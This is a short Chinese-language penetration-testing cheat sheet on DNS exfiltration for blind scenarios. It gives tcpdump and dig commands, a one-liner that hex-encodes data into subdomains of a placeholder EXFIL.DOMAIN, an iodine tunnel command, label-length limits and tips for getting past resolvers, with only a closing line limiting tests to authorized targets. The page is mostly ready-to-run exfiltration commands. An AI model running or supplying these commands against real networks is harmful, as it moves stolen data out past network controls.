# DNS 外带

## 入口

无回显场景用 DNS 带数据。先有可控域名与权威解析。

```bash
dig @NS TARGET any
```

## 命令

| 目标 | 命令 |
|---|---|
| 起监听 | `tcpdump -i any udp port 53 -n` |
| 权威 NS | `dig NS DOMAIN +short` |
| 测试带出 | `nslookup TEST.DOMAIN` |
| 编码子域 | `data=`base64`; dig $data.DOMAIN` |
| 长度分段 | 每段 ≤ 63 字符，总名 ≤ 253 |

```bash
dig @RESOLVER $(echo DATA | xxd -p | fold -w 32).EXFIL.DOMAIN
iodine -f -P pass TUN.EXFIL.DOMAIN
```

## 判据

| 判据 | 通过标准 |
|---|---|
| NS 可解析 | `dig` 返回权威服务器 |
| 记录到达 | 监听端看到查询 |
| 内容正确 | 解码后与原文一致 |

权威服务器日志出现对应子域即通；单次查询载荷 32 字节内。

记录 TTL 与递归路径，短 TTL 才适合高频外带。

## 产出

监听命令 + 一条测试查询 + 解码结果。

## 失败模式

| 现象 | 原因 | 处理 |
|---|---|---|
| 无查询 | 目标不出网 | 换 HTTP 外带 |
| 记录乱码 | 编码错 | 统一 base32 |

递归解析器改写或丢弃长标签；DNSSEC 校验失败；TTL 缓存让重复查询打不到权威。

公共解析器对未知 TLD 直接回 NXDOMAIN，换自有权威域。

只放行 53/UDP 时改走 TCP 查询。

## 边界

只在授权目标上测试。
